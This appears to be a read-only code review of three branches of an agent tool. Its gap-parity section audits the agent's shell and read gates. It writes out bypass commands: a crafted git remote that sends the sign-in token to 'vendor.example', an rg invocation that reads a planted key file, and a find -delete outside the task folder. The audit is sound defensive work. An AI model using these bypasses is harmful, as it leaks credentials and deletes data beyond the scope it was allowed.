# gap-review-2: gap-speed, gap-done, gap-parity (read-only review, 2026-12-10)

Heads read: card-row `ccc3088` (it moved from `7eb5b19` mid-review), gap-speed `e43292d` in full and `0a42ca2` re-tested only (its 3 newest
commits are NOT reviewed), gap-done `ff35a9d` (still on the old gap-speed), gap-parity `a942862` (HIPAA commit in). "Ran" = a probe or test
on the real functions; "read" = reading only. No product code changed. The page was not driven (no browser, no node_modules); no recording.

## gap-speed - MERGE AFTER FIX (1 and 2)
1. **Next with no row on screen says "Nothing's waiting." over a full rail** (ran; still red on `0a42ca2`). `railwalk.py:436` opens `_one`,
   then `start` builds the rail inside that transaction and reads it empty. `tests/processing/test_walk_api.py::test_the_concierge_routes_
   are_wrappers_of_the_walk`: green on card-row, red here. The new tests use a warm rail, so they miss it. Fix: read the rail before `_one`.
2. **Back builds the rail under the store's lock** (ran) - `railwalk.py:480`: after any write, every other writer waits behind the
   178-726 ms build plan-check named as the thing to remove. Same fix.
3. **An unchanged poll is stale for up to 15 s** (ran) - `server.py:3080` `CHAT_KEPT`: state no table holds (the browser pane) answers `same`.
4. **A first read now writes** (read) - `chatlog.py` `owed` runs the job on the request thread; an exception there loses the popped job.
5. `test_open_answers_with_the_chat_worker_stalled` passes on the old tree (pins nothing); `store.py:6476` `_no_went` is a second road
   beside `unmark`. Fixed on `0a42ca2`: the card raised after its turn ended is in its poll again (`test_chatlog` green; red on `e43292d`).
Tests: `test_presses_fast` 4 of 5 red on base, green on branch. tests/contract 1070 passed, lock green. No words added to agents, no dead code.

## gap-done - MERGE AFTER FIX (1 and 2; rebase on gap-speed's head, which merges clean)
1. **A stale stop kills a new agent** (ran) - `concierge.py:4236-4245`: Done during a write-up waits up to 600 s, then stops whatever
   session the task has THEN. Done, reopen, a new turn starts, the write-up ends: the new agent is closed on an open task.
   Fix: the delayed stop closes the session it was started for, and only while the task is still closed.
2. **A crash behind the close is logged, never retried, and the task says the opposite** (ran) - `concierge.py:4239-4247`,
   `terminal.py:3009`: with a close that raises, the session is out of the sessions and still alive, "Stopped the agent" is already written,
   and no tick or start tries again. Asked for: logged and retried, never lost. Fix: keep the owed stop, retry it, say it only once it is true.
3. **Quit inside the window loses the stop** (read) - the threads are daemons; `stops_settled` (`concierge.py:4254`) has no product
   caller; a kept server is followed again after a restart without a check that its task is closed.
4. `tests/processing/test_moves_instant.py:19` asserts 150 ms of wall clock: 5 green alone, 4 of 5 red on a loaded box (ran).
Holds: cards and held drafts are decided before the row closes, in the press (read); the plain Done pops the session at once; Done twice is
one Done; a queued Done carries the task it was pressed on (read). No assertion weakened; `test_walk_table.py:73` now rebuilds the rail after
each arrival, so no press on a stale rail is exercised. Inherits gap-speed 1. Contract and lock green; new tests red on gap-speed, green here.

## gap-parity - DO NOT MERGE until 1-4 are fixed
1. **CRITICAL: the code host's sign-in goes to a host the agent names, no card** (ran) - `shellgate.py:1012`: the config key is cut at `?`/`#`
   but the host is parsed past them. `git remote add origin 'https://vendor.example?@<code host>/northwind/ledger.git'`, then `git fetch`:
   the header is keyed to and sent to `vendor.example`. Base keyed by host. Fix: build the key from the parsed host and repo; refuse `? # \` and userinfo.
2. **HIGH: the never-list opens through "a listing"** (ran) - `readgate.py:75` `'--files' in w` takes a pattern for the flag:
   `rg --hidden -e --files -e . ~` runs and printed a planted key file (base: never). `fd --exec=cat`, `-Xcat` pass the gate too (gate only).
3. **HIGH: This computer OFF, writes outside the task's folders run unpressed** (ran) - `readgate.py:328`: `sed -i`, `sort -o`, `tar -C`,
   `git -C <outside> commit`, `cd <outside> && make` (base: a press). `ThisComputer.jsx` and security.md now say what is not so.
4. **HIGH: a delete outside runs in both modes** (ran) - `shellgate.py:225,299`: `find . <outside> -delete` judges the first root only.
5. MEDIUM: with reads unconditional, what the never-list omits is read with the switch off (gpg home, shell history, browser cookies,
   a password store, `/proc/self/environ`) - widen the list first (ran).
6. MEDIUM, HIPAA: `web_search` on a HIPAA card is refused with no network (ran). Left open (read): `web_fetch` of a results page, a search
   card called by its own tool, and `session_args(card=None)` (`agenttools.py:2808`) defaulting to Codex `web_search="live"` - fail shut.
   `OWN_SEARCH_ONLY` is a third answer to "is this HIPAA" beside two that exist.
7. LOW: most of `LOCAL`, `WAITS` and 2 of 6 `EDITS` pass on the old tree; `readgate.opened`/`READ_ALLOWED` are near dead.
Holds: the token is in the env of the one git child only - not in argv, a file or the answer; a push still presses.
Tests: 19 new red on base, green here; 10 `test_shell_gate` failures are red on base too; lock green; the full contract run did not finish.

## Merges (git merge --no-commit, current heads; "bundle" = taskuary/web, rebuilt anyway)
| into | gap-page | gap-turns | gap-mail | gap-bulk | gap-small | card-row |
|---|---|---|---|---|---|---|
| gap-speed | `server.py` + bundle | clean | clean | bundle | `store.py` + bundle | clean |
| gap-done | bundle | clean | clean | bundle | `store.py` + bundle | clean |
| gap-parity | clean | clean | clean | `bulkcard.py` | clean | clean |
gap-speed, gap-done and gap-parity merge clean with each other. Nothing was run on a merged tree.
`tests/test_card_invariants.py` seeds 40, 50 and 58 fail on card-row itself; other seeds fail only under load, on base and branch alike.
